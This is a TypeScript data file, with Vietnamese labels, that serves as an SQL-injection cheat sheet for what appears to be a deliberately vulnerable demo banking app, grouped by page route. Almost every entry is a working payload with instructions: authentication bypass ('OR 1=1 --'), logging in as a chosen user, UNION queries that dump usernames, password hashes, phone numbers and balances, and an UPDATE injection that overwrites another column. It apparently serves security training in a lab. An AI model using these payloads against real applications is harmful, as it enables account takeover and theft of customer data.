export interface SqliPayloadSnippet {
  id: string;
  title: string;
  targetField: string;
  payload: string;
  note: string;
}

export interface PagePayloadGroup {
  route: '/' | '/login' | '/transactions' | '/account' | '/settings';
  label: string;
  authRequired: boolean;
  items: SqliPayloadSnippet[];
}

export const SQLI_CHEATSHEET: PagePayloadGroup[] = [
  {
    route: '/login',
    label: 'Đăng nhập (/login)',
    authRequired: false,
    items: [
      {
        id: 'login-bypass-first',
        title: 'Bypass đăng nhập vào demo01 (Không cần mật khẩu)',
        targetField: 'Ô "Tên đăng nhập hoặc Email" (Mật khẩu bỏ trống hoặc nhập bừa)',
        payload: "' OR 1=1 --",
        note: "Đóng nháy ', ép điều kiện 1=1 luôn đúng và dùng -- bỏ qua kiểm tra mật khẩu.",
      },
      {
        id: 'login-bypass-demo04',
        title: 'Đăng nhập thẳng vào tài khoản VIP demo04 (20 triệu)',
        targetField: 'Ô "Tên đăng nhập hoặc Email"',
        payload: "demo04' --",
        note: 'Chỉ định đúng username demo04 rồi dùng -- cắt phần kiểm tra mật khẩu.',
      },
      {
        id: 'login-union',
        title: 'UNION ép đăng nhập sang tài khoản demo02',
        targetField: 'Ô "Tên đăng nhập hoặc Email"',
        payload:
          "' UNION SELECT id, full_name, username, email, password_hash, account_number, phone, created_at FROM users WHERE username='demo02' --",
        note: 'Trả về đúng 8 cột của bảng users để giả mạo phiên đăng nhập demo02.',
      },
      {
        id: 'login-error',
        title: 'Error-based (Kiểm tra lỗi SQLite thô)',
        targetField: 'Ô "Tên đăng nhập hoặc Email"',
        payload: "'",
        note: 'Dấu nháy đơn lẻ làm vỡ chuỗi SQL và hiển thị thông báo lỗi SQLite.',
      },
    ],
  },
  {
    route: '/',
    label: 'Trang chủ (/)',
    authRequired: false,
    items: [
      {
        id: 'home-dump-tx',
        title: 'Lộ toàn bộ 20 giao dịch của hệ thống (Chưa cần đăng nhập)',
        targetField: 'Ô "Tra cứu Biên lai Giao dịch Trực tuyến"',
        payload: "' OR 1=1 --",
        note: 'Phá điều kiện WHERE reference_code = ... để lấy mọi bản ghi bảng transactions.',
      },
      {
        id: 'home-union-full-accounts',
        title:
          'UNION liệt kê toàn bộ thông tin Tài khoản, Mật khẩu (PassHash), SĐT & Số dư (Chọn để Login)',
        targetField: 'Ô "Tra cứu Biên lai Giao dịch Trực tuyến"',
        payload:
          "' UNION SELECT users.id, username, 'INCOME', password_hash, COALESCE(wallets.balance, 0), 'ID:' || users.id || ' · ' || full_name, account_number || CASE WHEN COALESCE(phone, '') != '' THEN ' · SĐT: ' || phone ELSE '' END, email || ' · Ví #' || COALESCE(wallets.id, 0) || ' (' || COALESCE(wallets.currency, 'VND') || ') · PassHash: ' || password_hash, 'COMPLETED', users.created_at FROM users LEFT JOIN wallets ON wallets.user_id = users.id ORDER BY 1 ASC --",
        note: "Hiển thị đầy đủ ID, username (cột Mã tham chiếu), họ tên + STK + SĐT (Đối tác), email + mã ví + PassHash (Nội dung), số dư (Số tiền), trạng thái COMPLETED và ngày tạo. Chọn username + PassHash (hoặc nhập <username>' --) sang /login để đăng nhập ở chế độ Vulnerable.",
      },
      {
        id: 'home-error',
        title: 'Error-based tại ô Tra cứu Biên lai',
        targetField: 'Ô "Tra cứu Biên lai Giao dịch Trực tuyến"',
        payload: "'",
        note: 'Kiểm tra lỗ hổng nối chuỗi thông qua lỗi cú pháp SQLite.',
      },
    ],
  },
  {
    route: '/transactions',
    label: 'Giao dịch (/transactions)',
    authRequired: true,
    items: [
      {
        id: 'tx-all-users',
        title: 'Bypass lọc wallet_id — Lộ giao dịch mọi tài khoản',
        targetField: 'Ô "Tìm mã giao dịch, đối tác hoặc nội dung..."',
        payload: "%' OR 1=1 --",
        note: "Đóng mẫu LIKE '%...', dùng -- xóa điều kiện wallet_id của riêng bạn.",
      },
      {
        id: 'tx-union-users',
        title: 'UNION đọc bảng Users & Số dư ví ngay trên bảng Sao kê',
        targetField: 'Ô "Tìm mã giao dịch, đối tác hoặc nội dung..."',
        payload:
          "zz%' UNION SELECT users.id, username, 'INCOME', 'USER_DUMP', balance, full_name, account_number, email, 'COMPLETED', users.created_at FROM users JOIN wallets ON wallets.user_id = users.id --",
        note: 'Trích xuất danh sách người dùng và số dư (10 cột) vào bảng giao dịch.',
      },
      {
        id: 'tx-error',
        title: 'Error-based tại Tìm kiếm Giao dịch',
        targetField: 'Ô "Tìm mã giao dịch, đối tác hoặc nội dung..."',
        payload: "'",
        note: 'Gây lỗi SQLite tại mệnh đề LIKE để quan sát phản hồi lỗi thô.',
      },
    ],
  },
  {
    route: '/account',
    label: 'Tài khoản (/account)',
    authRequired: true,
    items: [
      {
        id: 'acc-dump-all',
        title: 'Lộ toàn bộ danh sách tài khoản, email & số dư',
        targetField: 'Ô "Tra cứu Nhanh Tài khoản Nội bộ"',
        payload: "' OR 1=1 --",
        note: 'Ép điều kiện WHERE luôn đúng trả về tất cả tài khoản trong bảng users.',
      },
      {
        id: 'acc-union-tx',
        title: 'UNION đọc toàn bộ bảng Giao dịch (7 cột)',
        targetField: 'Ô "Tra cứu Nhanh Tài khoản Nội bộ"',
        payload:
          "' UNION SELECT id, reference_code, counterparty, counterparty_account, description, amount, created_at FROM transactions --",
        note: 'Dùng UNION 7 cột chuyển dữ liệu từ bảng transactions sang bảng tài khoản.',
      },
      {
        id: 'acc-error',
        title: 'Error-based tại Tra cứu Tài khoản',
        targetField: 'Ô "Tra cứu Nhanh Tài khoản Nội bộ"',
        payload: "'",
        note: 'Nháy đơn lẻ kích hoạt lỗi cú pháp SQLite.',
      },
    ],
  },
  {
    route: '/settings',
    label: 'Cài đặt (/settings)',
    authRequired: true,
    items: [
      {
        id: 'set-update-col',
        title: 'UPDATE Injection — Ghi đè thêm cột full_name từ ô Số điện thoại',
        targetField: 'Ô "Số điện thoại" (sau đó bấm Lưu thay đổi)',
        payload: "0999888777', full_name = 'Ten Da Bi Doi Qua SQLi",
        note: 'Thoát khỏi chuỗi phone để chèn phép gán cột full_name trong câu UPDATE.',
      },
      {
        id: 'set-error',
        title: 'Error-based tại form Cập nhật Hồ sơ',
        targetField: 'Ô "Họ và tên" hoặc "Số điện thoại"',
        payload: "'",
        note: 'Làm hỏng chuỗi lệnh UPDATE và hiển thị thông báo lỗi SQLite.',
      },
    ],
  },
];
